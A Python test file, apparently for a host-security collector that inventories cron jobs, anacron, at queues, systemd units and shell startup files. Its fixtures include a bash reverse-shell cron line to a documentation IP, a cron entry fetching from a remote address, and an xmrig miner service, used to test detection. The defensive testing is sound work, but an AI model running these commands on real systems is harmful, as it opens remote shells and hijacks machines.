from __future__ import annotations

import hashlib

from guardiao import higiene, modelos
from guardiao.coletores import agendamentos as ag
from tests.base import Base

PASTA = "coletores/agendamentos/"
PASSWD = ("root:x:0:0:root:/root:/bin/bash\n"
          "daemon:x:1:1::/usr/sbin:/usr/sbin/nologin\n"
          "andre:x:1000:1000::/home/andre:/bin/bash\n"
          "outro:x:1001:1001::/home/outro:\n"
          "barra:x:1002:1002::/:/bin/sh\n"
          "Ruim!:x:1003:1003::/home/ruim:/bin/sh\n"
          "fora:x:1004:1004::/home/fora:/bin/bash\n")


def sha(texto: str) -> str:
    return hashlib.sha256(texto.encode()).hexdigest()


class TestAnalisadores(Base):
    def texto(self, nome):
        return self.amostra(PASTA + nome).decode()

    def test_crontab_sistema(self):
        e = ag._analisar_crontab(self.texto("crontab"), True)
        self.assertEqual([x["usuario"] for x in e], ["root", "root", "www-data"])
        self.assertEqual(e[0]["horario"], "17 * * * *")
        self.assertEqual((e[2]["horario"], e[2]["comando"]), ("@reboot", "/tmp/.x/kworker -c http://203.0.113.9/p"))

    def test_crontab_usuario(self):
        e = ag._analisar_crontab(self.texto("crontab-andre"), False)
        self.assertEqual([(x["horario"], x["usuario"]) for x in e], [("*/5 * * * *", None), ("@daily", None)])
        self.assertEqual(ag._analisar_crontab("", False), [])
        self.assertEqual(ag._analisar_crontab("* * *\n@hourly\n", False), [])

    def test_anacrontab(self):
        e = ag._analisar_anacrontab(self.texto("anacrontab"))
        self.assertEqual([(x["horario"], x["id"]) for x in e],
                         [("1 5", "cron.daily"), ("7 10", "cron.weekly"), ("@monthly 15", "cron.monthly")])

    def test_atq(self):
        t = ag._analisar_atq(self.texto("atq.txt"))
        self.assertEqual(t[0], {"id": "3", "horario": "Wed Dec 9 12:00:00 2026", "fila": "a", "usuario": "andre"})
        self.assertEqual(len(t), 2)

    def test_temporizadores(self):
        t = ag._analisar_temporizadores(self.texto("list-timers.txt") + "sem timer aqui\n")
        self.assertEqual(t, {"phpsessionclean.timer": True, "logrotate.timer": True,
                             "backup.timer": False, "minerador.timer": True})

    def test_unidade(self):
        s = ag._analisar_unidade("; c\nsolta=1\n[Service]\nExecStart=/a\nExecStart=\nExecStart=/b\nlixo\n")
        self.assertEqual(s, {"Service": {"ExecStart": ["/b"]}})


class TestAgendamentos(Base):
    def coletar(self, **kw):
        return ag.coletar(self.amb.leitor, self.cfg, self.agora, **kw)

    def texto(self, nome):
        return self.amostra(PASTA + nome).decode()

    def _cron(self):
        self.sim.arquivo("/etc/passwd", PASSWD)
        self.sim.arquivo("/etc/crontab", self.texto("crontab"))
        self.sim.arquivo("/etc/cron.d/sysstat", self.texto("cron.d-sysstat"))
        self.sim.arquivo("/etc/cron.d/ignorado.dpkg-old", "* * * * * root /bin/x\n")
        self.sim.link("/etc/cron.d/link", "/tmp/x")
        self.sim.arquivo("/etc/cron.daily/logrotate", "#!/bin/sh\nlogrotate\n", modo=0o755)
        self.sim.arquivo("/etc/cron.daily/.placeholder", "")
        self.sim.link("/etc/cron.daily/estranho", "/tmp/y")
        self.sim.pasta("/etc/cron.daily/subpasta")
        self.sim.arquivo("/etc/anacrontab", self.texto("anacrontab"))
        self.sim.programar("crontab_usuario", self.texto("crontab-andre"), args={"usuario": "andre"})
        self.sim.programar("crontab_usuario", "no crontab for x\n", codigo=1)
        self.sim.programar("atq", self.texto("atq.txt"))

    def test_cron_completo(self):
        self._cron()
        c = self.coletar(tipos=("agendamento",))
        self.assertEqual((c.erros, c.descartados), ({}, {}))
        por = {}
        for f in c.fatos:
            por.setdefault(f.dados["origem"], []).append(f.dados)
        self.assertEqual({k: len(v) for k, v in por.items()},
                         {"crontab_sistema": 3, "cron_d": 2, "cron_periodico": 2, "anacron": 3,
                          "crontab_usuario": 2, "at": 2})
        www = next(d for d in por["crontab_sistema"] if d["usuario"] == "www-data")
        self.assertEqual(www["comando"], "/tmp/.x/kworker -c http://203.0.113.9/p")
        self.assertEqual(www["arquivo"], higiene.caminho_seguro("/etc/crontab"))
        per = {d["arquivo"]: d for d in por["cron_periodico"]}
        logrotate = per[higiene.caminho_seguro("/etc/cron.daily/logrotate")]
        self.assertEqual((logrotate["sha256"], logrotate["horario"], logrotate["comando"]),
                         (sha("#!/bin/sh\nlogrotate\n"), "daily", None))
        self.assertIsNone(per[higiene.caminho_seguro("/etc/cron.daily/estranho")]["sha256"])
        self.assertEqual({d["usuario"] for d in por["crontab_usuario"]}, {"andre"})
        self.assertEqual({d["usuario"] for d in por["at"]}, {"andre", "root"})
        # sem pasta do spool: crontab de toda conta do passwd (nologin também), nunca de nome inválido
        usuarios = sorted(c.args["usuario"] for c in self.sim.comandos("crontab_usuario"))
        self.assertEqual(usuarios, ["andre", "barra", "daemon", "fora", "outro", "root", "www-data"])  # www-data vem de usuarios_web
        for f in c.fatos:
            modelos.validar_fato(f)
        # comando é hostil: não aparece em chave nem em outro campo
        self.assertNotIn("203.0.113.9", repr([(f.chave, {k: v for k, v in f.dados.items() if k != "comando"})
                                              for f in c.fatos]))
        self.assertEqual(self.sim.comandos("systemctl_temporizadores"), [])

    REVERSA = "* * * * * bash -i >& /dev/tcp/203.0.113.5/4444 0>&1\n"
    PASSWD_WEB = "root:x:0:0:root:/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\n"

    def _fatos_usuario(self, c):
        return [f.dados for f in c.fatos if f.dados["origem"] == "crontab_usuario"]

    def test_crontab_do_www_data_com_nologin(self):
        self.sim.arquivo("/etc/passwd", self.PASSWD_WEB)
        self.sim.arquivo("/var/spool/cron/crontabs/www-data", self.REVERSA, modo=0o600)
        self.sim.programar("crontab_usuario", self.REVERSA, args={"usuario": "www-data"})
        self.sim.programar("crontab_usuario", "no crontab\n", codigo=1)
        c = self.coletar(tipos=("agendamento",))
        self.assertEqual(c.erros, {})
        (d,) = self._fatos_usuario(c)
        self.assertEqual((d["usuario"], d["horario"], d["arquivo"]), ("www-data", "* * * * *", None))
        self.assertEqual(d["comando"], "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1")
        for f in c.fatos:
            modelos.validar_fato(f)
            self.assertNotIn("203.0.113.5", f.chave)
        self.assertEqual([x.args["usuario"] for x in self.sim.comandos("crontab_usuario")], ["www-data"])

    def test_spool_ausente_usa_passwd_e_usuarios_web(self):
        self.sim.arquivo("/etc/passwd", self.PASSWD_WEB)
        self.sim.programar("crontab_usuario", self.REVERSA, args={"usuario": "www-data"})
        self.sim.programar("crontab_usuario", "no crontab\n", codigo=1)
        cfg = {"web": {"usuarios_web": ["nginx", "nome ruim"]}}
        c = ag.coletar(self.amb.leitor, cfg, self.agora, tipos=("agendamento",))
        self.assertEqual([d["usuario"] for d in self._fatos_usuario(c)], ["www-data"])
        self.assertEqual(sorted(x.args["usuario"] for x in self.sim.comandos("crontab_usuario")),
                         ["nginx", "root", "www-data"])
        self.assertEqual(ag._donos_de_crontab(self.amb.leitor, None), ["root", "www-data"])

    def test_spool_so_com_root_nao_consulta_outras(self):
        self.sim.arquivo("/etc/passwd", self.PASSWD_WEB)
        self.sim.arquivo("/var/spool/cron/crontabs/root", "")
        self.sim.programar("crontab_usuario", "", codigo=0)
        self.coletar(tipos=("agendamento",))
        self.assertEqual([x.args["usuario"] for x in self.sim.comandos("crontab_usuario")], ["root"])

    def test_spool_nome_invalido_ignorado(self):
        self.sim.arquivo("/etc/passwd", self.PASSWD_WEB)
        self.sim.arquivo("/var/spool/cron/crontabs/a b", "")
        self.sim.arquivo("/var/spool/cron/crontabs/..x", "")
        self.sim.arquivo("/var/spool/cron/crontabs/-x", "")
        self.sim.arquivo("/var/spool/cron/crontabs/www-data", "")
        self.assertEqual(ag._donos_de_crontab(self.amb.leitor, None), ["www-data"])

    def test_limite_de_donos(self):
        self.sim.arquivo("/etc/passwd", "")
        for i in range(ag.MAX_DONOS + 5):
            self.sim.arquivo(f"/var/spool/cron/crontabs/u{i:04d}", "")
        donos = ag._donos_de_crontab(self.amb.leitor, None)
        self.assertEqual((len(donos), donos[0]), (ag.MAX_DONOS, "u0000"))

    def test_ferramentas_ausentes(self):
        self.sim.arquivo("/etc/passwd", PASSWD)
        c = self.coletar(tipos=("agendamento",))
        self.assertEqual((c.fatos, c.erros, c.coletados), ([], {}, ("agendamento",)))
        self.assertEqual(len(self.sim.comandos("crontab_usuario")), 1)

    def test_codigo_de_erro(self):
        self.sim.arquivo("/etc/passwd", PASSWD)
        self.sim.programar("crontab_usuario", codigo=2)
        c = self.coletar(tipos=("agendamento",))
        # AG-02: o crontab recusado vira fato "ilegivel" do usuário, não erro do tipo inteiro
        self.assertEqual(c.erros, {})
        self.assertIn("ilegivel: código de saída 2", [f.dados["horario"] for f in c.fatos])
        self.sim.programar("crontab_usuario", codigo=1)
        self.sim.programar("atq", codigo=1)
        c = self.coletar(tipos=("agendamento",))
        self.assertEqual(c.erros, {"agendamento": "atq: código de saída 1"})

    def test_atq_truncado_e_vazio(self):
        self.sim.arquivo("/etc/passwd", "")
        self.sim.programar("atq", "x" * (5 * 1024 * 1024))
        self.assertEqual(self.coletar(tipos=("agendamento",)).erros, {"agendamento": "atq: saída truncada"})
        self.sim.programar("atq", "")
        c = self.coletar(tipos=("agendamento",))
        self.assertEqual((c.fatos, c.erros), ([], {}))

    # ---- AG-01 / AG-02 ----
    SHELL_REVERSA = "bash -i >& /dev/tcp/203.0.113.5/4444 0>&1"

    def comandos(self, c):
        return [f.dados["comando"] for f in c.fatos]

    def horarios(self, c):
        return [(f.dados["origem"], f.dados["usuario"], f.dados["horario"]) for f in c.fatos]

    def test_comentarios_nao_escondem_crontab_de_usuario(self):
        self.sim.arquivo("/etc/passwd", "")
        self.sim.arquivo("/var/spool/cron/crontabs/www-data", "")
        self.sim.programar("crontab_usuario", "#\n" * 5000 + "* * * * * " + self.SHELL_REVERSA + "\n",
                           args={"usuario": "www-data"})
        c = self.coletar(tipos=("agendamento",))
        self.assertEqual(self.comandos(c), [self.SHELL_REVERSA])

    def test_comentarios_nao_escondem_crontab_e_cron_d(self):
        self.sim.arquivo("/etc/passwd", "")
        texto = "# x\n\n" * 5000 + "* * * * * root " + self.SHELL_REVERSA + "\n"
        self.sim.arquivo("/etc/crontab", texto)
        self.sim.arquivo("/etc/cron.d/x", texto)
        self.sim.arquivo("/etc/anacrontab", "#\n" * 5000 + "1 5 id " + self.SHELL_REVERSA + "\n")
        c = self.coletar(tipos=("agendamento",))
        self.assertEqual([f.dados["origem"] for f in c.fatos], ["crontab_sistema", "cron_d", "anacron"])
        self.assertEqual(self.comandos(c), [self.SHELL_REVERSA] * 3)

    def test_linhas_uteis_demais(self):
        self.sim.arquivo("/etc/passwd", "")
        self.sim.arquivo("/var/spool/cron/crontabs/andre", "")
        self.sim.programar("crontab_usuario", "".join(f"{i % 60} * * * * /bin/x{i}\n"
                                                      for i in range(ag.MAX_LINHAS + 3)))
        self.sim.arquivo("/etc/cron.d/x", "".join(f"* * * * * root /bin/y{i}\n" for i in range(ag.MAX_LINHAS + 1)))
        self.sim.arquivo("/etc/anacrontab", "".join(f"1 5 id{i} /bin/z\n" for i in range(ag.MAX_LINHAS + 1)))
        c = self.coletar(tipos=("agendamento",))
        ilegiveis = [h for h in self.horarios(c) if h[2].startswith("ilegivel")]
        self.assertEqual(ilegiveis, [("cron_d", None, "ilegivel: linhas demais"),
                                     ("anacron", "root", "ilegivel: linhas demais"),
                                     ("crontab_usuario", "andre", "ilegivel: linhas demais")])
        self.assertEqual(len(c.fatos), 3 * ag.MAX_LINHAS + 3)
        self.assertFalse(ag._linhas_demais("#\n" * (ag.MAX_LINHAS + 5) + "* * * * * x\n"))
        ileg = next(f for f in c.fatos if f.dados["horario"] == "ilegivel: linhas demais")
        self.assertEqual((ileg.dados["comando"], ileg.dados["sha256"]), (None, None))
        modelos.validar_fato(ileg)

    def _crontab_www_data_ilegivel(self, **saida):
        self.sim.arquivo("/etc/passwd", "")
        self.sim.arquivo("/etc/crontab", "17 * * * * root /bin/sistema\n")
        self.sim.arquivo("/var/spool/cron/crontabs/www-data", "")
        self.sim.arquivo("/var/spool/cron/crontabs/andre", "")
        self.sim.programar("crontab_usuario", "* * * * * /bin/andre\n", args={"usuario": "andre"})
        self.sim.programar("crontab_usuario", args={"usuario": "www-data"}, **saida)
        c = self.coletar(tipos=("agendamento",))
        self.assertEqual(c.erros, {})
        self.assertIn("agendamento", c.coletados)
        h = self.horarios(c)
        self.assertIn(("crontab_sistema", "root", "17 * * * *"), h)
        self.assertIn(("crontab_usuario", "andre", "* * * * *"), h)
        return h

    def test_crontab_truncado_nao_cega_a_coleta(self):
        h = self._crontab_www_data_ilegivel(saida="* * * * * x\n" * (1024 * 1024))
        self.assertIn(("crontab_usuario", "www-data", "ilegivel: saída truncada"), h)

    def test_crontab_com_tempo_esgotado_nao_cega_a_coleta(self):
        h = self._crontab_www_data_ilegivel(esgotou=True)
        self.assertIn(("crontab_usuario", "www-data", "ilegivel: tempo esgotado"), h)

    def test_sem_passwd(self):
        c = self.coletar(tipos=("agendamento", "arquivo_inicializacao"))
        self.assertEqual(c.erros, {"agendamento": "falha ao ler os agendamentos",
                                   "arquivo_inicializacao": "falha ao ler os arquivos de inicialização"})

    def test_comando_hostil_longo_e_cortado(self):
        self.sim.arquivo("/etc/passwd", "")
        self.sim.arquivo("/etc/crontab", "* * * * * root " + "A" * 20000 + "\n")
        c = self.coletar(tipos=("agendamento",))
        self.assertEqual(c.descartados, {})
        self.assertLessEqual(len(c.fatos[0].dados["comando"]), modelos.LIMITE_HOSTIL)


class TestUnidades(Base):
    def coletar(self, **kw):
        return ag.coletar(self.amb.leitor, self.cfg, self.agora, **kw)

    def texto(self, nome):
        return self.amostra(PASTA + nome).decode()

    def test_unidades(self):
        self.sim.programar("systemctl_temporizadores", self.texto("list-timers.txt"))
        base = "/etc/systemd/system"
        self.sim.arquivo(f"{base}/minerador.service", self.texto("minerador.service"), mtime=1_700_000_000)
        self.sim.arquivo(f"{base}/minerador.timer", self.texto("minerador.timer"))
        self.sim.arquivo(f"{base}/backup.timer", "[Timer]\nOnCalendar=daily\nUnit=bkp.service\n")
        self.sim.arquivo(f"{base}/estatica.service", "[Service]\nExecStart=/bin/true\n")
        self.sim.link(f"{base}/mascarada.service", "/dev/null")
        self.sim.link(f"{base}/ligada.service", "/opt/x/ligada.service")
        self.sim.pasta(f"{base}/pasta.service")
        self.sim.arquivo(f"{base}/notas.txt", "x")
        self.sim.link(f"{base}/multi-user.target.wants/minerador.service", f"{base}/minerador.service")
        self.sim.link(f"{base}/timers.target.wants/minerador.timer", f"{base}/minerador.timer")
        self.sim.arquivo(f"{base}/arquivo.wants", "")
        self.sim.link("/run/systemd/units/invocation:minerador.service", "abc")
        self.sim.arquivo("/run/systemd/system/transitoria.socket", "[Socket]\nListenStream=9\n")
        self.sim.arquivo("/run/systemd/system/minerador.service", "duplicada\n")
        self.sim.arquivo("/lib/systemd/system/logrotate.timer", "[Timer]\nOnCalendar=daily\n")
        c = self.coletar(tipos=("unidade_systemd",))
        self.assertEqual((c.erros, c.descartados), ({}, {}))
        por = {f.chave: f.dados for f in c.fatos}
        self.assertEqual(set(por), {"minerador.service", "minerador.timer", "backup.timer", "estatica.service",
                                    "mascarada.service", "ligada.service", "transitoria.socket", "logrotate.timer"})
        m = por["minerador.service"]
        self.assertEqual((m["habilitada"], m["ativa"], m["estado_arquivo"], m["usuario"], m["origem"]),
                         (True, True, "enabled", "nobody", "etc"))
        self.assertIn("xmrig", m["exec_start"])
        self.assertEqual(m["modificado_em"], "2023-11-14T22:13:20Z")
        self.assertEqual((por["minerador.timer"]["dispara"], por["minerador.timer"]["ativa"]),
                         ("minerador.service", True))
        self.assertEqual((por["backup.timer"]["dispara"], por["backup.timer"]["ativa"],
                          por["backup.timer"]["estado_arquivo"]), ("bkp.service", False, "static"))
        self.assertEqual(por["mascarada.service"]["estado_arquivo"], "masked")
        self.assertEqual((por["ligada.service"]["estado_arquivo"], por["ligada.service"]["sha256"]), ("linked", None))
        self.assertEqual((por["transitoria.socket"]["origem"], por["transitoria.socket"]["dispara"]),
                         ("run", "transitoria.service"))
        self.assertEqual(por["logrotate.timer"]["origem"], "usr")
        for f in c.fatos:
            modelos.validar_fato(f)
            self.assertNotIn("xmrig", f.chave)
        self.assertEqual(self.sim.comandos("atq"), [])

    def test_systemctl_ausente_e_erro(self):
        c = self.coletar(tipos=("unidade_systemd",))
        self.assertEqual((c.fatos, c.erros), ([], {}))
        self.sim.programar("systemctl_temporizadores", codigo=1)
        c = self.coletar(tipos=("unidade_systemd",))
        self.assertEqual(c.erros, {"unidade_systemd": "list-timers: código de saída 1"})

    def test_pasta_por_link_e_erro(self):
        self.sim.programar("systemctl_temporizadores", "")
        self.sim.arquivo("/tmp/x/a.service", "[Service]\n")
        self.sim.link("/etc/systemd/system", "/tmp/x")
        c = self.coletar(tipos=("unidade_systemd",))
        self.assertEqual(c.erros, {"unidade_systemd": "falha ao ler as unidades do systemd"})


class TestInicializacao(Base):
    def coletar(self, **kw):
        return ag.coletar(self.amb.leitor, self.cfg, self.agora, **kw)

    def test_arquivos(self):
        self.sim.arquivo("/etc/passwd", PASSWD)
        self.sim.arquivo("/etc/rc.local", "#!/bin/sh\nexit 0\n", modo=0o755)
        self.sim.arquivo("/etc/profile", "x\n")
        self.sim.arquivo("/etc/profile.d/bash_completion.sh", "y\n")
        self.sim.pasta("/etc/profile.d/sub")
        self.sim.arquivo("/etc/ld.so.preload", "/lib/x.so\n")
        self.sim.link("/etc/environment", "/tmp/env")
        self.sim.arquivo("/root/.bashrc", "r\n", modo=0o600)
        self.sim.arquivo("/home/andre/.profile", "p\n")
        self.sim.arquivo("/home/andre/.ssh/rc", "s\n")
        self.sim.link("/home/fora", "/root")       # pasta pessoal por link: nunca seguida
        c = self.coletar(tipos=("arquivo_inicializacao",))
        self.assertEqual(c.erros, {})
        self.assertEqual(c.descartados, {"arquivo_inicializacao": 4})
        por = {f.chave: f.dados for f in c.fatos}
        cs = higiene.caminho_seguro
        self.assertEqual(set(por), {cs(p) for p in ("/etc/rc.local", "/etc/profile", "/etc/profile.d/bash_completion.sh",
                                                    "/etc/ld.so.preload", "/etc/environment", "/root/.bashrc",
                                                    "/home/andre/.profile", "/home/andre/.ssh/rc")})
        rc = por[cs("/etc/rc.local")]
        self.assertEqual((rc["classe"], rc["executavel"], rc["sha256"], rc["tamanho"]),
                         ("rc_local", True, sha("#!/bin/sh\nexit 0\n"), 17))
        self.assertEqual((por[cs("/etc/environment")]["sha256"], por[cs("/etc/ld.so.preload")]["classe"]),
                         (None, "ld_preload"))
        self.assertEqual((por[cs("/root/.bashrc")]["usuario"], por[cs("/root/.bashrc")]["modo"]), ("root", "0600"))
        self.assertEqual(por[cs("/home/andre/.ssh/rc")]["classe"], "ssh_rc")
        for f in c.fatos:
            modelos.validar_fato(f)
        self.assertEqual(self.sim.comandos(), [])

    def test_arquivo_grande_fica_sem_soma(self):
        self.sim.arquivo("/etc/passwd", "")
        self.sim.arquivo("/etc/profile", "x\n")
        original = ag.MAX_RESUMO
        ag.MAX_RESUMO = 1
        try:
            c = self.coletar(tipos=("arquivo_inicializacao",))
        finally:
            ag.MAX_RESUMO = original
        self.assertIsNone(c.fatos[0].dados["sha256"])

    def test_motivo_seguro(self):
        self.assertEqual(ag._motivo_seguro(ValueError("outra coisa"), "padrão"), "padrão")
        self.assertEqual(ag._motivo_seguro(OSError("atq: x"), "padrão"), "padrão")
